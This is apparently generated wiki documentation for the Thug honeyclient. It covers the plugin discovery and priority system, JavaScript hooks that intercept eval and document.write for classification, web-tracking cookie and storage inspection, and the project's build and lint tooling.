Sources: [thug/Plugins/ThugPlugins.py:30-90](), [thug/Plugins/plugins/PRE-TestPlugin-999/Handler.py:1-28](), [thug/Plugins/plugins/POST-TestPlugin-999/Handler.py:1-28]()

---

## Priority System

**Plugin discovery and ordering — `ThugPlugins.get_plugins()`:**

The `get_plugin_prio` method [thug/Plugins/ThugPlugins.py:56-65]() extracts the priority from the third segment of the directory name. If the segment is missing or non-numeric, the plugin is assigned the next available low-priority value starting at `FIRST_LOW_PRIO = 1000`.

| Priority range | Classification | Guarantee |
|---|---|---|
| 1 – 999 | High-priority | Executed in ascending numeric order |
| ≥ 1000 | Low-priority | Executed after all high-priority plugins; relative order undefined |

If two plugins share the same numeric priority, both run but their relative order is not guaranteed.

After all plugins are collected, they are sorted by priority value [thug/Plugins/ThugPlugins.py:90]():

```python
self.plugins = sorted(plugins.items(), key=lambda x: x[1])
```

Sources: [thug/Plugins/ThugPlugins.py:51-90]()

---

## Plugin Discovery Flow

**Diagram: Plugin discovery and execution sequence**

```mermaid
sequenceDiagram
    participant "thug.py" as thugpy
    participant "ThugPlugins.__init__" as TPI
    participant "ThugPlugins.get_plugins" as TPG
    participant "os.listdir(PLUGINS_PATH)" as FS
    participant "ThugPlugins.run" as TPR
    participant "Handler (plugin)" as H

    thugpy->>"ThugPlugins.__init__": "ThugPlugins(phase, thugObj)"
    "ThugPlugins.__init__"->>"ThugPlugins.get_plugins": "get_plugins()"
    "ThugPlugins.get_plugins"->>"os.listdir(PLUGINS_PATH)": "scan directory"
    "os.listdir(PLUGINS_PATH)"-->>"ThugPlugins.get_plugins": "list of entries"
    "ThugPlugins.get_plugins"->>"ThugPlugins.get_plugins": "filter by phase prefix"
    "ThugPlugins.get_plugins"->>"ThugPlugins.get_plugins": "check for Handler.py"
    "ThugPlugins.get_plugins"->>"ThugPlugins.get_plugins": "sort by priority"
    thugpy->>"ThugPlugins.run": "__call__() -> run()"
    loop "for each plugin"
        "ThugPlugins.run"->>"Handler (plugin)": "__import__(name.Handler)"
        "ThugPlugins.run"->>"Handler (plugin)": "verifyObject(IPlugin, handler)"
        "ThugPlugins.run"->>"Handler (plugin)": "handler.run(thugObj, log)"
    end
```

Sources: [thug/Plugins/ThugPlugins.py:40-115]()

---

## The `IPlugin` Interface

The interface is defined using `zope.interface` in [thug/Plugins/IPlugin.py:1-31]():

```python
class IPlugin(zope.interface.Interface):
    def run(thug, log):
        """
        Parameters:
        @thug:  Thug class main instance
        @log:   Thug root logger
        """
```

Every plugin's `Handler` class must declare `@implementer(IPlugin)` and define the `run` method with the correct signature. Before calling `run`, `ThugPlugins.run()` calls `verifyObject(IPlugin, p)` [thug/Plugins/ThugPlugins.py:112](). If the interface is not correctly implemented, a `BrokenImplementation` exception is caught and a warning is logged; the plugin is skipped rather than crashing the analysis.

| Parameter | Type | Description |
|---|---|---|
| `thug` | `Thug` instance | The main Thug object (holds all analysis state and options) |
| `log` | `logging.Logger` | The root `"Thug"` logger (also carries `ThugOpts`, `ThugLogging`, etc. as attributes) |

Sources: [thug/Plugins/IPlugin.py:1-31](), [thug/Plugins/ThugPlugins.py:92-115]()

---

## Writing a Plugin

**Diagram: Plugin code structure mapped to interfaces**

```mermaid
graph TD
    subgraph "Plugin Package Directory"
        DIR["PRE-MyPlugin-10/"]
        INIT["__init__.py (empty)"]
        HP["Handler.py"]
    end

    subgraph "Handler.py contents"
        IMP["from zope.interface import implementer"]
        IPLUG["from thug.Plugins.IPlugin import IPlugin"]
        DEC["@implementer(IPlugin)"]
        CLS["class Handler"]
        RUN["def run(self, thug, log)"]
    end

    subgraph "ThugPlugins runtime"
        VERIFY["verifyObject(IPlugin, handler_instance)"]
        CALL["handler_instance.run(thugObj, log)"]
    end

    DIR --> INIT
    DIR --> HP
    HP --> IMP
    HP --> IPLUG
    HP --> DEC
    DEC --> CLS
    CLS --> RUN
    RUN --> VERIFY
    VERIFY --> CALL
```

A minimal plugin looks exactly like the bundled test plugins at [thug/Plugins/plugins/PRE-TestPlugin-999/Handler.py:1-28]():

```python
from zope.interface import implementer
from thug.Plugins.IPlugin import IPlugin

@implementer(IPlugin)
class Handler:
    def run(self, thug, log):
        log.debug(thug)
        log.debug(log)
```

To install a plugin, copy the plugin package directory into the plugins path (e.g., `/etc/thug/plugins/`). The directory name must follow the `[PHASE]-[NAME]-[PRIORITY]` convention or the plugin will be ignored.

Sources: [thug/Plugins/plugins/PRE-TestPlugin-999/Handler.py:1-28](), [thug/Plugins/plugins/POST-TestPlugin-999/Handler.py:1-28](), [thug/Plugins/IPlugin.py:1-31]()

---

## Key Constants and Identifiers

The following constants are defined at module level in `ThugPlugins.py` and control discovery behavior:

| Constant | Value | Purpose |
|---|---|---|
| `PLUGINS_PATH` | `thug.__plugins_path__` | Root directory scanned for plugins |
| `HANDLER_NAME` | `"Handler"` | Required class name inside `Handler.py` |
| `HANDLER_MODULE` | `"Handler.py"` | Required filename in each plugin directory |
| `FIRST_LOW_PRIO` | `1000` | Starting priority assigned to plugins without a numeric priority |
| `PRE_ANALYSIS_PLUGINS` | `"PRE"` | Phase token for pre-analysis plugins |
| `POST_ANALYSIS_PLUGINS` | `"POST"` | Phase token for post-analysis plugins |

Sources: [thug/Plugins/ThugPlugins.py:30-36]()

---

## Execution Lifecycle in Context

**Diagram: Plugin execution relative to the analysis pipeline**

```mermaid
flowchart TD
    START(["ThugAPI.analyze() called"])
    PRE["ThugPlugins(PRE_ANALYSIS_PLUGINS, self)()"]
    ANALYSIS["p(args[0]) — core analysis\n(DFT, Window, HTTPSession, ...)"]
    POST["ThugPlugins(POST_ANALYSIS_PLUGINS, self)()"]
    END(["Analysis complete"])

    START --> PRE
    PRE --> ANALYSIS
    ANALYSIS --> POST
    POST --> END

    PRE -.->|"verifyObject + run(thug, log)\nfor each PRE-*-N plugin"| PRE
    POST -.->|"verifyObject + run(thug, log)\nfor each POST-*-N plugin"| POST
```

- **PRE plugins** run before any HTTP requests or DOM processing. Useful for blacklist checks, setup, or configuration validation.
- **POST plugins** run after all analysis is complete and logs are written. Useful for log extraction, correlation, reporting, or cleanup.

Both PRE and POST `ThugPlugins` instances are independent — each performs its own directory scan filtered to its respective phase prefix.

Sources: [thug/Plugins/ThugPlugins.py:40-115](), [docs/source/plugins.rst:12-19]()

---

## Log Output

When a plugin is successfully discovered and executed, Thug emits a warning-level log line identifying the plugin, phase, and priority:

```
[PLUGIN][TestPlugin] Phase: PRE_ANALYSIS Priority: 999
```

This is produced by [thug/Plugins/ThugPlugins.py:104-108]():

```python
log.warning(
    "[PLUGIN][%s] Phase: %s_ANALYSIS Priority: %d",
    name.split("-")[1],
    self.phase,
    prio,
)
```

If interface verification fails, the plugin is skipped and the exception message is logged as a warning instead.

Sources: [thug/Plugins/ThugPlugins.py:92-115](), [docs/source/plugins.rst:108-131]()

---

# Page: JavaScript Hooks

# JavaScript Hooks

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.gitattributes](.gitattributes)
- [docs/Makefile](docs/Makefile)
- [docs/make.bat](docs/make.bat)
- [docs/source/_static/.gitignore](docs/source/_static/.gitignore)
- [docs/source/configuration.rst](docs/source/configuration.rst)
- [docs/source/docker.rst](docs/source/docker.rst)
- [docs/source/index.rst](docs/source/index.rst)
- [docs/source/intro.rst](docs/source/intro.rst)
- [docs/source/jshooks.rst](docs/source/jshooks.rst)
- [docs/source/logging.rst](docs/source/logging.rst)
- [docs/source/plugins.rst](docs/source/plugins.rst)
- [docs/source/usage.rst](docs/source/usage.rst)
- [thug/Analysis/awis/__init__.py](thug/Analysis/awis/__init__.py)
- [thug/DOM/JSEngine.py](thug/DOM/JSEngine.py)
- [thug/DOM/JSInspector.py](thug/DOM/JSInspector.py)
- [thug/Magic/Magic.py](thug/Magic/Magic.py)
- [thug/Plugins/IPlugin.py](thug/Plugins/IPlugin.py)
- [thug/Plugins/ThugPlugins.py](thug/Plugins/ThugPlugins.py)
- [thug/Plugins/plugins/POST-TestPlugin-999/Handler.py](thug/Plugins/plugins/POST-TestPlugin-999/Handler.py)
- [thug/Plugins/plugins/POST-TestPlugin-999/__init__.py](thug/Plugins/plugins/POST-TestPlugin-999/__init__.py)
- [thug/Plugins/plugins/PRE-TestPlugin-999/Handler.py](thug/Plugins/plugins/PRE-TestPlugin-999/Handler.py)
- [thug/Plugins/plugins/PRE-TestPlugin-999/__init__.py](thug/Plugins/plugins/PRE-TestPlugin-999/__init__.py)
- [thug/WebTracking/Cookies.py](thug/WebTracking/Cookies.py)
- [thug/WebTracking/WebStorage.py](thug/WebTracking/WebStorage.py)
- [thug/WebTracking/WebTracking.py](thug/WebTracking/WebTracking.py)
- [thug/conf/scripts/atob.js](thug/conf/scripts/atob.js)
- [thug/conf/scripts/btoa.js](thug/conf/scripts/btoa.js)

</details>



This page documents Thug's JavaScript hooks system: how user-defined JavaScript files are loaded into the V8 execution context before page scripts run, and how the built-in `eval` and `document.write` intercept scripts capture and classify obfuscated code. For information about the Python-level pre/post analysis plugin system, see [9.1](#9.1). For details on how the JSEngine context is initialized overall, see [4.4](#4.4).

---

## Overview

The JS hooks system provides two complementary capabilities:

1. **User-defined hooks** — `.js` files placed in the hooks directory are evaluated in the V8 context before any page content runs. This lets you override or wrap any browser global (e.g., `eval`, `Array.prototype.push`, `XMLHttpRequest`) with custom JavaScript.

2. **Built-in intercept hooks** — Thug automatically installs two interception scripts (`eval.js` and `write.js`) that record the arguments passed to `eval()` and `document.write()`. After each script execution, `JSInspector` reads those captured arguments, classifies them using the YARA classifier pipeline, and logs them as code snippets.

---

## Hook Loading Sequence

Hook loading happens inside `JSEngine.init_scripts()`, which is called by `JSEngine.init_context()` once the V8 context is created.

**Diagram: JS hook loading order within `JSEngine.init_scripts`**

```mermaid
flowchart TD
    A["JSEngine.init_context(window)"]
    B["JSEngine.do_init_context(window)\n(creates V8.JSContext)"]
    C["JSEngine.init_scripts()"]
    D["init_scripts_thug(ctxt)\nloads thug.js"]
    E["init_scripts_atob(ctxt)\nloads atob.js"]
    F["init_scripts_btoa(ctxt)\nloads btoa.js"]
    G["init_scripts_storage(ctxt)\nloads storage.js (IE < 8)"]
    H["init_scripts_date(ctxt)\nloads date.js (IE < 9)"]
    I["init_scripts_builtin(ctxt)\nconfigures Map/Set/WeakMap/WeakSet"]
    J["init_scripts_message_event(ctxt)\nloads message-event.js"]
    K["init_hooks(ctxt)"]
    L["sorted .js files from\nthug.__hooks_path__\n(alphabetical)"]
    M["eval.js from\nthug.__scripts_path__"]
    N["write.js from\nthug.__scripts_path__"]
    O["JSEngine.init_symbols()"]

    A --> B
    A --> C
    A --> O
    C --> D --> E --> F --> G --> H --> I --> J --> K
    K --> L
    K --> M
    K --> N
```

Sources: [thug/DOM/JSEngine.py:219-229](), [thug/DOM/JSEngine.py:195-217](), [thug/DOM/JSEngine.py:243-246]()

---

## User-Defined Hook Files

### Directory

User-defined hooks are read from the path stored in `thug.__hooks_path__`. On a standard installation this resolves to `/etc/thug/hooks`. If the directory does not exist, no user hooks are loaded.

### Discovery and Ordering

The `init_hooks` method in `JSEngine` lists the directory, filters for files ending in `.js`, and sorts them with Python's built-in `sorted()`. Because `sorted()` uses lexicographic order, file names with numeric prefixes must be zero-padded to maintain the intended sequence.

[thug/DOM/JSEngine.py:195-208]()

| File name | Evaluation order |
|-----------|-----------------|
| `01-setup.js` | 1st |
| `02-override.js` | 2nd |
| `10-detect.js` | 3rd |
| `9-late.js` | Evaluated **after** `9` but **before** `10` due to lexicographic order — use `09-late.js` instead |

> **Note:** The string `'10'` sorts before `'9'` lexicographically. Prefix single-digit filenames with `0` when you have ten or more hooks.

### How Hooks Are Evaluated

Each hook file is opened and its contents are passed to `ctxt.eval()` inside the active V8 context. Because hooks run before any page scripts, any symbol defined or overridden in a hook is visible to subsequently evaluated page code.

If multiple hook files define the same symbol, the last file evaluated (the one last alphabetically) wins.

---

## Built-In Intercept Hooks: `eval.js` and `write.js`

After all user hooks are loaded, `init_hooks` loads two intercept scripts from `thug.__scripts_path__`:

- `eval.js` — wraps the global `eval` function to capture each argument before invoking the original.
- `write.js` — wraps `document.write` similarly.

Both scripts are parameterized at load time using `%`-style string substitution:

```
ctxt.eval(js_code % {"name": symbol[0], "saved": symbol[1]})
```

The `name` and `saved` values come from `log.ThugLogging.eval_symbol` and `log.ThugLogging.write_symbol` respectively. These are two-element tuples: `symbol[0]` is the JavaScript variable name into which intercepted arguments are accumulated, and `symbol[1]` is the name under which the original function is saved.

Sources: [thug/DOM/JSEngine.py:209-217]()

---

## JSInspector: Reading Intercepted Arguments

`JSInspector` is instantiated around each script execution. Its `run()` method evaluates the script, then unconditionally calls `dump()` to harvest any arguments captured by the intercept hooks.

**Diagram: `JSInspector` data flow**

```mermaid
flowchart LR
    SCRIPT["script string\n(page JS)"]
    RUN["JSInspector.run()"]
    CTXEVAL["ctxt.eval(self.script)"]
    DUMP["JSInspector.dump()"]
    DUMPEVAL["JSInspector.dump_eval()"]
    DUMPWRITE["JSInspector.dump_write()"]
    LOCALS["ctxt.locals\n(V8 context locals)"]
    EVALSYM["eval_symbol[0]\n(JS variable)"]
    WRITESYM["write_symbol[0]\n(JS variable)"]
    JSCLASSIFY["log.JSClassifier.classify()"]
    HTMLCLASSIFY["log.HTMLClassifier.classify()"]
    ADDCODE["log.ThugLogging.add_code_snippet()"]
    BEHAVIOR["log.ThugLogging.add_behavior_warn()"]

    SCRIPT --> RUN
    RUN --> CTXEVAL
    CTXEVAL --> DUMP
    DUMP --> DUMPEVAL
    DUMP --> DUMPWRITE
    LOCALS --> EVALSYM --> DUMPEVAL
    LOCALS --> WRITESYM --> DUMPWRITE
    DUMPEVAL --> BEHAVIOR
    DUMPEVAL --> JSCLASSIFY
    DUMPEVAL --> ADDCODE
    DUMPWRITE --> BEHAVIOR
    DUMPWRITE --> HTMLCLASSIFY
    DUMPWRITE --> ADDCODE
```

Sources: [thug/DOM/JSInspector.py:108-136](), [thug/DOM/JSInspector.py:39-73](), [thug/DOM/JSInspector.py:75-106]()

### `dump_eval()`

[thug/DOM/JSInspector.py:39-73]()

1. Reads the variable named by `log.ThugLogging.eval_symbol[0]` from `ctxt.locals`.
2. For each string in the accumulated list:
   - Logs a behavior warning: `[eval] Deobfuscated argument: <script>`.
   - Calls `log.JSClassifier.classify(url, script)` to run YARA JS rules.
   - Calls `log.ThugLogging.add_code_snippet(script, language="Javascript", relationship="eval argument", check=True, force=True)`.
3. Deletes both the accumulator variable and the saved-original variable from `ctxt.locals`.

### `dump_write()`

[thug/DOM/JSInspector.py:75-106]()

Identical flow for `document.write` arguments:

1. Reads the variable named by `log.ThugLogging.write_symbol[0]` from `ctxt.locals`.
2. For each string:
   - Logs a behavior warning: `[document.write] Deobfuscated argument: <html>`.
   - Calls `log.HTMLClassifier.classify(url, html)`.
   - Calls `log.ThugLogging.add_code_snippet(html, language="HTML", relationship="document.write argument", check=True, force=True)`.
3. Cleans up both variables from `ctxt.locals`.

---

## Relationship Between User Hooks and Intercept Hooks

**Diagram: Evaluation order within one V8 context lifetime**

```mermaid
sequenceDiagram
    participant "JSEngine" as eng
    participant "V8 Context" as ctx
    participant "User Hook Files" as uhf
    participant "eval.js / write.js" as builtin
    participant "Page Scripts" as page
    participant "JSInspector" as insp

    eng->>ctx: "create context (V8.JSContext)"
    eng->>ctx: "eval thug.js, atob.js, btoa.js, ..."
    eng->>uhf: "sorted .js files from __hooks_path__"
    uhf-->>ctx: "ctxt.eval(hook_code) for each"
    eng->>builtin: "eval.js % {name, saved}"
    builtin-->>ctx: "wraps eval(), saves original"
    eng->>builtin: "write.js % {name, saved}"
    builtin-->>ctx: "wraps document.write(), saves original"
    page->>ctx: "ctxt.eval(page_script) via JSInspector.run()"
    ctx-->>insp: "execution complete"
    insp->>ctx: "read ctxt.locals[eval_symbol]"
    insp->>ctx: "read ctxt.locals[write_symbol]"
    insp->>insp: "classify + log_code_snippet"
```

Sources: [thug/DOM/JSEngine.py:195-229](), [thug/DOM/JSInspector.py:112-136]()

---

## Writing a User Hook

A hook file is a plain JavaScript file. It can define new functions, reassign globals, or wrap existing functions. Below is an illustrative pattern for wrapping `eval` while preserving the original behaviour.

```javascript
var saved_eval = this.eval;

this.eval = function() {
    // custom logic before eval
    var returnValue = saved_eval.apply(this, arguments);
    // custom logic after eval
    return returnValue;
};
```

When this file is in the hooks directory, it runs before `eval.js`. Because `eval.js` is loaded after user hooks and uses `symbol[1]` as the name for the saved original, the chain stays intact: `eval.js` saves whatever `eval` was at the point it runs (which would be the user's wrapper), so both the user wrapper and Thug's intercept layer remain active.

Sources: [docs/source/jshooks.rst:103-134]()

---

## Summary Table

| Component | File | Role |
|-----------|------|------|
| `JSEngine.init_hooks` | `thug/DOM/JSEngine.py` | Discovers, sorts, and evaluates user `.js` hook files; installs `eval.js` and `write.js` |
| `thug.__hooks_path__` | package `__init__` | Resolved path to the hooks directory (default `/etc/thug/hooks`) |
| `thug.__scripts_path__` | package `__init__` | Path to built-in scripts including `eval.js` and `write.js` |
| `JSInspector` | `thug/DOM/JSInspector.py` | Wraps each script execution; harvests, classifies, and logs intercepted `eval` and `document.write` arguments |
| `JSInspector.dump_eval` | `thug/DOM/JSInspector.py` | Processes captured `eval` arguments via `JSClassifier` |
| `JSInspector.dump_write` | `thug/DOM/JSInspector.py` | Processes captured `document.write` arguments via `HTMLClassifier` |
| `log.ThugLogging.eval_symbol` | logging subsystem | Two-element tuple `(accumulator_name, saved_name)` for `eval` interception |
| `log.ThugLogging.write_symbol` | logging subsystem | Two-element tuple `(accumulator_name, saved_name)` for `document.write` interception |

Sources: [thug/DOM/JSEngine.py:195-217](), [thug/DOM/JSInspector.py:1-136]()

---

# Page: Web Tracking Inspection

# Web Tracking Inspection

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [thug/DOM/JSInspector.py](thug/DOM/JSInspector.py)
- [thug/Magic/Magic.py](thug/Magic/Magic.py)
- [thug/Plugins/IPlugin.py](thug/Plugins/IPlugin.py)
- [thug/Plugins/ThugPlugins.py](thug/Plugins/ThugPlugins.py)
- [thug/Plugins/plugins/POST-TestPlugin-999/Handler.py](thug/Plugins/plugins/POST-TestPlugin-999/Handler.py)
- [thug/Plugins/plugins/POST-TestPlugin-999/__init__.py](thug/Plugins/plugins/POST-TestPlugin-999/__init__.py)
- [thug/Plugins/plugins/PRE-TestPlugin-999/Handler.py](thug/Plugins/plugins/PRE-TestPlugin-999/Handler.py)
- [thug/Plugins/plugins/PRE-TestPlugin-999/__init__.py](thug/Plugins/plugins/PRE-TestPlugin-999/__init__.py)
- [thug/WebTracking/Cookies.py](thug/WebTracking/Cookies.py)
- [thug/WebTracking/WebStorage.py](thug/WebTracking/WebStorage.py)
- [thug/WebTracking/WebTracking.py](thug/WebTracking/WebTracking.py)

</details>



## Purpose and Scope

The Web Tracking module observes how a page under analysis uses HTTP cookies and the Web Storage API (`localStorage` / `sessionStorage`). When enabled, it emits structured warnings for each tracking signal it detects, so that analysts can identify persistence and fingerprinting techniques used by malicious pages.

This page covers the three source files in `thug/WebTracking/`: `WebTracking.py`, `Cookies.py`, and `WebStorage.py`. It does **not** cover the YARA-based `CookieClassifier` (see [Content Classification](#6)) or the storage of cookie values in the logging backend (see [Logging System](#7)).

---

## Module Structure

The module lives entirely inside `thug/WebTracking/` and consists of three classes with a clear composition hierarchy.

**Module layout:**

| File | Class | Role |
|---|---|---|
| `thug/WebTracking/WebTracking.py` | `WebTracking` | Public façade; gate-checks the `web_tracking` flag |
| `thug/WebTracking/Cookies.py` | `Cookies` | Inspects attributes of each HTTP `Set-Cookie` header |
| `thug/WebTracking/WebStorage.py` | `WebStorage` | Monitors `localStorage` and `sessionStorage` operations |

**Class composition diagram:**

```mermaid
classDiagram
    class WebTracking {
        +cookies : Cookies
        +webstorage : WebStorage
        +inspect_response(response)
        +inspect_storage_setitem(storage, key, value)
        +inspect_storage_removeitem(storage, key)
        +inspect_storage_clear(storage)
    }
    class Cookies {
        +cookie_id : int
        +cookies : set
        +inspect(response)
        -_do_inspect_cookies(response)
        -_inspect_cookie_expires(cookie)
        -_inspect_cookie_domain_initial_dot(cookie)
        -_inspect_cookie_path(cookie)
        -_inspect_cookie_port(cookie)
        -_inspect_cookie_secure(cookie)
    }
    class WebStorage {
        +storage : dict
        +inspect_set_item(storage, key, value)
        +inspect_remove_item(storage, key)
        +inspect_clear(storage)
    }
    WebTracking --> Cookies
    WebTracking --> WebStorage
```

Sources: [thug/WebTracking/WebTracking.py:1-54](), [thug/WebTracking/Cookies.py:1-92](), [thug/WebTracking/WebStorage.py:1-40]()

---

## Enabling Web Tracking

Every method in `WebTracking` checks `log.ThugOpts.web_tracking` before delegating to `Cookies` or `WebStorage`. If the flag is not set, the method returns immediately without any inspection or logging.

```
inspect_response        → if not log.ThugOpts.web_tracking: return
inspect_storage_setitem → if not log.ThugOpts.web_tracking: return
inspect_storage_removeitem → if not log.ThugOpts.web_tracking: return
inspect_storage_clear   → if not log.ThugOpts.web_tracking: return
```

The `web_tracking` option is part of the `ThugOpts` configuration object. See [ThugOpts Configuration Options](#3.2) for how to set it from the CLI or the programmatic API.

Sources: [thug/WebTracking/WebTracking.py:33-54]()

---

## Cookie Inspection

### Invocation Flow

`WebTracking.inspect_response` is called after each HTTP response is received. It delegates to `Cookies.inspect`, which handles both the final response and any redirect history that preceded it.

**Cookie inspection data flow:**

```mermaid
flowchart TD
    HTTPresp["HTTP response object"]
    WT["WebTracking.inspect_response(response)"]
    flag{"log.ThugOpts.web_tracking?"}
    CI["Cookies.inspect(response)"]
    hist{"response.history?"}
    doR["_do_inspect_cookies(redirect_resp)"]
    doF["_do_inspect_cookies(final_resp)"]
    perCookie["for cookie in response.cookies"]
    logVal["log.warning TRACKING Cookie #N value"]
    expires["_inspect_cookie_expires"]
    domain["_inspect_cookie_domain_initial_dot"]
    path["_inspect_cookie_path"]
    port["_inspect_cookie_port"]
    secure["_inspect_cookie_secure"]
    incr["cookie_id += 1"]

    HTTPresp --> WT
    WT --> flag
    flag -->|"False"| skip["return"]
    flag -->|"True"| CI
    CI --> hist
    hist -->|"Yes"| doR
    hist -->|"No"| doF
    doR --> doF
    doF --> perCookie
    perCookie --> logVal
    logVal --> expires
    expires --> domain
    domain --> path
    path --> port
    port --> secure
    secure --> incr
```

Sources: [thug/WebTracking/Cookies.py:73-91](), [thug/WebTracking/WebTracking.py:32-36]()

### Cookie Attribute Checks

Each cookie is assigned a sequential integer ID (`cookie_id`, starting at 1) that appears in every log message for that cookie. The following attribute checks are applied in order by `_do_inspect_cookies`:

| Check method | Condition | Warning message template |
|---|---|---|
| `_inspect_cookie_expires` | `cookie.expires` is set and more than 365 days in the future | `[TRACKING] [Cookie #N] Expiring at <date> (more than 365 days from now)` |
| `_inspect_cookie_expires` | `cookie.expires` is set and already in the past | `[TRACKING] [Cookie #N] Expired at <date>` |
| `_inspect_cookie_domain_initial_dot` | `cookie.domain_specified` and `cookie.domain_initial_dot` | `[TRACKING] [Cookie #N] Domain starting with initial dot: <domain>` |
| `_inspect_cookie_path` | `cookie.path_specified` | `[TRACKING] [Cookie #N] Path: <path>` |
| `_inspect_cookie_port` | `cookie.port_specified` | `[TRACKING] [Cookie #N] Port: <port>` |
| `_inspect_cookie_secure` | `cookie.secure` | `[TRACKING] [Cookie #N] Secure flag set` |

The expiration threshold is controlled by the module-level constant `MAX_COOKIE_EXPIRES_DAYS = 365` defined at [thug/WebTracking/Cookies.py:24]().

All warnings are issued via `log.warning`, which routes them through Thug's behavior logging infrastructure.

Sources: [thug/WebTracking/Cookies.py:35-84]()

---

## Web Storage Inspection

### Invocation Points

`WebStorage` monitors three Web Storage operations. The `inspect_*` methods in `WebTracking` are called from the JavaScript-side storage emulation layer whenever `localStorage` or `sessionStorage` is modified.

**Call sites → WebTracking methods → WebStorage methods:**

```mermaid
flowchart LR
    subgraph "JS Storage emulation (Window/storage.js)"
        setItem["storage.setItem(key, value)"]
        removeItem["storage.removeItem(key)"]
        clear["storage.clear()"]
    end
    subgraph "WebTracking facade"
        wt_set["WebTracking.inspect_storage_setitem(storage, key, value)"]
        wt_rem["WebTracking.inspect_storage_removeitem(storage, key)"]
        wt_clr["WebTracking.inspect_storage_clear(storage)"]
    end
    subgraph "WebStorage"
        ws_set["WebStorage.inspect_set_item(storage, key, value)"]
        ws_rem["WebStorage.inspect_remove_item(storage, key)"]
        ws_clr["WebStorage.inspect_clear(storage)"]
    end

    setItem --> wt_set --> ws_set
    removeItem --> wt_rem --> ws_rem
    clear --> wt_clr --> ws_clr
```

Sources: [thug/WebTracking/WebTracking.py:38-54](), [thug/WebTracking/WebStorage.py:29-39]()

### Warning Messages

Each Web Storage operation emits a single `log.warning` with the `[TRACKING]` prefix:

| Operation | Warning message template |
|---|---|
| `setItem` | `[TRACKING] [<storage> setItem] <key> = <value>` |
| `removeItem` | `[TRACKING] [<storage> removeItem] <key>` |
| `clear` | `[TRACKING] [<storage> clear]` |

The `storage` argument is the name of the storage type (e.g. `"localStorage"` or `"sessionStorage"`) as passed from the emulation layer.

Sources: [thug/WebTracking/WebStorage.py:30-39]()

---

## Output and Downstream Logging

All `[TRACKING]` messages are emitted through the standard Python `logging` module via `log.warning`. Because `log` is the `"Thug"` logger, these messages flow into the same logging handlers as behavioral warnings produced elsewhere in the engine.

Downstream consumers such as `ThugLogging.add_behavior_warn` may capture and store these warnings into MongoDB or the JSON log, depending on the active logging backends. See [Logging System](#7) for how behavioral warnings are stored.

The `WebStorage.storage` dictionary attribute (defined in `__init__`) is present but is not written to by the current inspection methods — inspection is entirely read-through and produces only log output.

Sources: [thug/WebTracking/WebStorage.py:26-27](), [thug/WebTracking/WebTracking.py:1-54]()

---

# Page: Development

# Development

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.codecov.yml](.codecov.yml)
- [.github/workflows/codeql.yml](.github/workflows/codeql.yml)
- [.github/workflows/linux.yml](.github/workflows/linux.yml)
- [.github/workflows/osx.yml](.github/workflows/osx.yml)
- [docs/source/build.rst](docs/source/build.rst)
- [pyproject.toml](pyproject.toml)
- [tests/functional/test_asyncprefetch.py](tests/functional/test_asyncprefetch.py)
- [thug/Logging/modules/ExploitGraph.py](thug/Logging/modules/ExploitGraph.py)
- [tools/distributed/requirements.txt](tools/distributed/requirements.txt)
- [tox.ini](tox.ini)
- [utils/requirements.txt](utils/requirements.txt)

</details>



This page covers the development workflow, project structure, code quality tooling, and contribution practices for the Thug codebase. For details on the test suite itself, see [Testing](#10.1). For CI/CD pipeline configuration and GitHub Actions workflows, see [CI/CD and Build System](#10.2).

---

## Project Layout

Thug is a standard Python package built with `setuptools`. The following table shows the top-level directories relevant to contributors.

| Directory | Purpose |
|---|---|
| `thug/` | All production source code |
| `tests/` | Functional and unit tests |
| `docs/` | Sphinx documentation source |
| `tools/` | Auxiliary scripts (e.g., distributed mode helper) |
| `utils/` | Utility scripts (e.g., BSON tools) |
| `.github/workflows/` | GitHub Actions CI definitions |

The package entry point is defined in [pyproject.toml:107-108](), mapping the `thug` command to `thug.thug:main`.

---

## Build System

Thug uses `setuptools` as its build backend, configured entirely via [pyproject.toml]().

**Build backend declaration** — [pyproject.toml:1-7]()

```
build-system:
  requires: setuptools>=65.5.1, appdirs, wheel
  build-backend: setuptools.build_meta
```

**Version** is read dynamically from `thug.__version__` [pyproject.toml:133-134]().

**Supported platforms** are `linux` and `darwin` [pyproject.toml:126-130]().

**Python version requirement** is `>=3.10` [pyproject.toml:22]().

### Optional Dependency Groups

Contributors installing for development should use the `test` extra, which pulls in all other non-shellcode optional groups.

| Extra | Packages included | Use case |
|---|---|---|
| `elasticsearch` | `elasticsearch` | ElasticSearch logging backend |
| `exploitgraph` | `pygraphviz` | Exploit graph PNG/SVG generation |
| `image` | `pytesseract`, `weasyprint` | Screenshot and OCR support |
| `shellcode` | `speakeasy-emulator` | Windows shellcode emulation |
| `documentation` | `sphinx`, `python-docs-theme` | Building HTML docs |
| `test` | all of `elasticsearch`, `exploitgraph`, `image` + test tools | Full development install |

[pyproject.toml:72-105]()

To install a full development environment:

```
pip install '.[test]'
```

Sources: [pyproject.toml:72-105]()

---

## Code Quality Tooling

The following diagram maps each tool to the configuration file and the stage at which it runs.

**Figure: Code Quality Tools and Their Configuration Locations**

```mermaid
graph TD
    subgraph "Configuration Files"
        PYPROJ["pyproject.toml"]
        TOXINI["tox.ini"]
        PRECOMMIT[".pre-commit-config.yaml"]
    end

    subgraph "Static Analysis Tools"
        PYLINT["pylint\n(max-line-length=150)"]
        RUFF["ruff\n(excludes docs/)"]
        PRECOMMITHOOK["pre-commit hooks"]
    end

    subgraph "Test & Coverage Tools"
        PYTEST["pytest\n(--timeout 60 --exitfirst --cov=thug)"]
        CODECOV["codecov\n(XML report upload)"]
        COVERAGE["coverage.py\n(omits IPlugin.py)"]
    end

    subgraph "Test Runner"
        TOX["tox\n(py310-py314)"]
    end

    PYPROJ -->|"[tool.pylint]"| PYLINT
    PYPROJ -->|"[tool.ruff]"| RUFF
    PYPROJ -->|"[tool.pytest.ini_options]"| PYTEST
    PYPROJ -->|"[tool.coverage.run]"| COVERAGE
    TOXINI --> TOX
    TOX --> PYTEST
    TOX --> PRECOMMITHOOK
    PYTEST --> COVERAGE
    COVERAGE --> CODECOV
```

Sources: [pyproject.toml:136-185](), [tox.ini:32-36]()

### pylint

Configuration lives in `[tool.pylint]` in [pyproject.toml:139-177]().

Notable settings:

| Setting | Value |
|---|---|
| `max-line-length` | 150 |
| `max-returns` | 8 |
| `extension-pkg-whitelist` | `yara`, `pylibemu` |
| `ignore-patterns` | `IThugAPI.py`, `IPlugin.py` |

